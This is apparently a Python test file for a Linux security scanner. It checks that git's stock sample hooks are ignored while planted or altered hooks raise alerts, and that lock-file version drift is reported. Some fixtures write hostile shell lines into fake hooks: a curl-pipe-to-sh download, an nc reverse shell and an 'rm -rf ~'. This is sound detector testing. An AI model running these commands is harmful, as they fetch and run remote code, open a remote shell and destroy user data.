#!/usr/bin/env python3
"""r35 bc: git's own sample hooks are not dropped files (and nothing else hides as one); a lock file that no longer
says what is installed is said"""
import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from test_fuzzfix import BIN, Base, load, write   # noqa: E402

SAMPLE = "#!/bin/sh\n#\n# An example hook script to verify what is about to be committed.\n#\n# synthetic test copy\nexit 0\n"


@unittest.skipIf(os.name == "nt", "runs the shell functions of a Linux server tool")
class Samples(Base):
    def setUp(self):
        super().setUp()
        self.drop = self.t + "/drop"
        self.tpl = self.t + "/tpl/hooks"
        os.makedirs(self.drop)
        self.x(write(self.tpl + "/pre-commit.sample", SAMPLE))
        self.x(write(self.tpl + "/update.sample", SAMPLE.replace("committed", "updated")))

    @staticmethod
    def x(path):
        os.chmod(path, 0o755)
        return path

    def repo(self, at):
        """a git folder as git lays one out: HEAD, objects/, hooks/"""
        write(at + "/HEAD", "ref: refs/heads/main\n")
        os.makedirs(at + "/objects", exist_ok=True)
        os.makedirs(at + "/hooks", exist_ok=True)
        return at + "/hooks"

    def run_check(self, templates=None):
        self.env["VORWATCH_GIT_TEMPLATES"] = templates or self.tpl
        return self.sh('DROPPER_PATHS="%s"; DROPPER_SCAN=true\ncheck_dropper_files' % self.drop)

    def test_unchanged_samples_in_a_repository_are_passed_over(self):
        hooks = self.repo(self.drop + "/clone/.git")
        shutil.copy(self.tpl + "/pre-commit.sample", hooks)
        shutil.copy(self.tpl + "/update.sample", hooks)
        self.x(write(self.drop + "/clone/run.sh", "#!/bin/sh\n"))
        out = self.run_check()
        self.assertNotIn(".sample", out)
        self.assertIn("clone/run.sh", out)          # the check itself still runs

    def test_bare_repository_and_template_folder(self):
        shutil.copy(self.tpl + "/pre-commit.sample", self.repo(self.drop + "/srv.git"))
        os.makedirs(self.drop + "/mytpl/info")
        write(self.drop + "/mytpl/description", "x\n")
        os.makedirs(self.drop + "/mytpl/hooks")
        shutil.copy(self.tpl + "/update.sample", self.drop + "/mytpl/hooks/")
        self.assertNotIn("ALERT", self.run_check())

    def test_runnable_template_files_are_quiet_until_changed(self):
        git = self.drop + "/r/.git"
        self.repo(git)
        for rel in ("description", "info/exclude"):
            write(os.path.dirname(self.tpl) + "/" + rel, "stock\n")
            self.x(write(git + "/" + rel, "stock\n"))
        tpl = os.path.dirname(self.tpl) + "/hooks"
        os.makedirs(tpl, exist_ok=True)
        self.assertNotIn("ALERT", self.run_check(templates=tpl))
        self.x(write(git + "/description", "#!/bin/sh\nid\n"))
        self.assertIn("r/.git/description", self.run_check(templates=tpl))

    def test_planted_payload_under_a_sample_name_alerts(self):
        hooks = self.repo(self.drop + "/r/.git")
        self.x(write(hooks + "/pre-commit.sample", "#!/bin/sh\ncurl -s http://203.0.113.9/x | sh\n"))
        self.assertIn("r/.git/hooks/pre-commit.sample", self.run_check())

    def test_sample_with_a_line_added_alerts(self):
        hooks = self.repo(self.drop + "/r/.git")
        self.x(write(hooks + "/pre-commit.sample", SAMPLE + "nc -e /bin/sh 203.0.113.9 4444\n"))
        self.assertIn("pre-commit.sample", self.run_check())

    def test_sample_outside_a_hooks_folder_alerts(self):
        os.makedirs(self.drop + "/x")
        self.x(shutil.copy(self.tpl + "/pre-commit.sample", self.drop + "/x/"))
        self.assertIn("x/pre-commit.sample", self.run_check())

    def test_hooks_folder_that_is_not_in_a_git_folder_alerts(self):
        os.makedirs(self.drop + "/a/hooks")
        self.x(shutil.copy(self.tpl + "/pre-commit.sample", self.drop + "/a/hooks/"))
        self.assertIn("a/hooks/pre-commit.sample", self.run_check())

    def test_renamed_hook_alerts(self):
        hooks = self.repo(self.drop + "/r/.git")
        self.x(shutil.copy(self.tpl + "/pre-commit.sample", hooks + "/pre-commit"))   # git runs this one
        self.assertIn("r/.git/hooks/pre-commit", self.run_check())

    def test_unknown_hook_name_alerts(self):
        hooks = self.repo(self.drop + "/r/.git")
        shutil.copy(self.tpl + "/pre-commit.sample", self.tpl + "/evil.sample")
        self.x(shutil.copy(self.tpl + "/evil.sample", hooks))
        self.assertIn("evil.sample", self.run_check())

    def test_template_in_a_watched_folder_proves_nothing(self):
        bad = self.drop + "/fake/hooks"
        self.x(write(bad + "/pre-commit.sample", "#!/bin/sh\nrm -rf ~\n"))
        hooks = self.repo(self.drop + "/r/.git")
        self.x(shutil.copy(bad + "/pre-commit.sample", hooks))
        self.assertIn("r/.git/hooks/pre-commit.sample", self.run_check(templates=bad))

    @unittest.skipUnless(shutil.which("git"), "git is not installed")
    def test_real_git_init_is_quiet(self):
        """this machine's own git and its own templates, read only; the repository is made in the test folder"""
        self.env.pop("VORWATCH_GIT_TEMPLATES", None)
        r = subprocess.run(["git", "init", "-q", self.drop + "/real"], capture_output=True, env=self.env, timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)
        samples = [f for f in os.listdir(self.drop + "/real/.git/hooks") if f.endswith(".sample")]
        if not samples:
            self.skipTest("this git ships no sample hooks")
        out = self.sh('DROPPER_PATHS="%s"; DROPPER_SCAN=true\ncheck_dropper_files' % self.drop)
        self.assertNotIn("ALERT", out)


class Drift(Base):
    def setUp(self):
        super().setUp()
        self.lib = load("vorwatch-libscan")
        self.p = self.t + "/proj"

    def notes(self, lock):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            self.lib.lock_drift(lock, self.lib.parse_file(lock))
        return [l for l in buf.getvalue().splitlines() if l.startswith("NOTE\t")]

    def npm(self, name, ver, at="node_modules/"):
        write(self.p + "/" + at + name + "/package.json", json.dumps({"name": name, "version": ver}))

    def test_npm_lock_older_than_installed(self):
        lock = write(self.p + "/package-lock.json", json.dumps({"lockfileVersion": 3, "packages": {
            "": {"name": "app"}, "node_modules/lodash": {"version": "4.17.15"},
            "node_modules/a/node_modules/lodash": {"version": "4.17.10"}, "node_modules/same": {"version": "1.0.0"}}}))
        self.npm("lodash", "4.17.21")
        self.npm("lodash", "4.17.10", "node_modules/a/node_modules/")      # nested copy matches: nothing said
        self.npm("same", "1.0.0")
        out = self.notes(lock)
        self.assertEqual(len(out), 1, out)
        self.assertIn("lock file says lodash 4.17.15 but 4.17.21 is installed (the lock is older than what is installed); "
                      "results are from the lock, the installed copy was not checked", out[0])
        # nothing changes in what is matched: the lock's version is the package
        self.assertIn(("npm", "lodash", "4.17.15"), self.lib.parse_file(lock))

    def test_installed_older_than_the_lock_and_v1_lock(self):
        lock = write(self.p + "/package-lock.json", json.dumps({"lockfileVersion": 1, "dependencies": {
            "express": {"version": "4.19.2"}}}))
        self.npm("express", "4.17.1")
        out = self.notes(lock)
        self.assertEqual(len(out), 1, out)
        self.assertIn("express 4.19.2 but 4.17.1 is installed (what is installed differs from the lock)", out[0])

    def test_no_node_modules_says_nothing(self):
        lock = write(self.p + "/package-lock.json", json.dumps({"packages": {"node_modules/lodash": {"version": "4.17.15"}}}))
        self.assertEqual(self.notes(lock), [])

    def test_lock_path_cannot_leave_the_folder(self):
        lock = write(self.p + "/package-lock.json", json.dumps({"packages": {
            "node_modules/../../etc": {"version": "1.0.0"}}}))
        os.makedirs(self.p + "/node_modules")
        write(self.t + "/etc/package.json", json.dumps({"version": "9.9.9"}))
        self.assertEqual(self.notes(lock), [])

    def test_yarn_lock_by_name(self):
        lock = write(self.p + "/yarn.lock", '# yarn lockfile v1\n\nminimist@^1.2.0:\n  version "1.2.5"\n  resolved "x"\n')
        self.npm("minimist", "1.2.8")
        out = self.notes(lock)
        self.assertEqual(len(out), 1, out)
        self.assertIn("minimist 1.2.5 but 1.2.8 is installed", out[0])

    def test_python_lock_and_virtualenv(self):
        lock = write(self.p + "/requirements.txt", "Django==3.2.0\nrequests==2.31.0\n")
        sp = self.p + "/.venv/lib/python3.12/site-packages/"
        write(sp + "django-4.2.1.dist-info/METADATA", "Metadata-Version: 2.1\nName: Django\nVersion: 4.2.1\n\nbody\n")
        write(sp + "requests-2.31.0.dist-info/METADATA", "Name: requests\nVersion: 2.31.0\n")
        out = self.notes(lock)
        self.assertEqual(len(out), 1, out)
        self.assertIn("lock file says Django 3.2.0 but 4.2.1 is installed (the lock is older than what is installed); "
                      "results are from the lock, and the installed copy is checked too", out[0])

    def test_many_are_counted(self):
        lock = write(self.p + "/package-lock.json", json.dumps({"packages": {
            "node_modules/p%d" % i: {"version": "1.0.0"} for i in range(13)}}))
        for i in range(13):
            self.npm("p%d" % i, "2.0.0")
        out = self.notes(lock)
        self.assertEqual(len(out), 11)
        self.assertIn("3 more package(s)", out[-1])

    def test_whole_scan_prints_the_note_offline(self):
        write(self.p + "/package-lock.json", json.dumps({"packages": {"node_modules/lodash": {"version": "4.17.15"}}}))
        self.npm("lodash", "4.17.21")
        os.makedirs(self.t + "/osvdb")       # an offline database folder: nothing is asked of OSV.dev
        closed = "http://127.0.0.1:9"
        env = dict(self.env, VORWATCH_LIB_ROOTS=self.p, VORWATCH_PAR_NO_PIP="1", VORWATCH_OSV_DB=self.t + "/osvdb",
                   http_proxy=closed, https_proxy=closed, HTTP_PROXY=closed, HTTPS_PROXY=closed)
        r = subprocess.run([sys.executable, BIN + "/vorwatch-libscan"], capture_output=True, text=True, env=env, timeout=120)
        self.assertIn("NOTE\t%s: lock file says lodash 4.17.15 but 4.17.21 is installed" % os.path.join(self.p, "package-lock.json"), r.stdout)

    @unittest.skipIf(os.name == "nt", "shell")
    def test_shell_shows_the_note(self):
        stub = ('_libgate() { return 0; }; KEV_SCAN=false; scan_libraries() { printf "STAT\\tnpm\\t1\\t1 source(s)\\n'
                'NOTE\\t/p/package-lock.json: lock file says a 1.0 but 1.2 is installed\\nOK\\tcomplete\\n"; }\n')
        out = self.sh(stub + 'cmd_libs; echo ---; LIB_SCAN=true; check_libraries; report_libraries_text')
        self.assertIn("NOTE: /p/package-lock.json: lock file says a 1.0 but 1.2 is installed", out)
        self.assertIn("  note: /p/package-lock.json: lock file says a 1.0 but 1.2 is installed", out.split("---")[1])
        self.assertNotIn("ALERT", out)


if __name__ == "__main__":
    unittest.main()
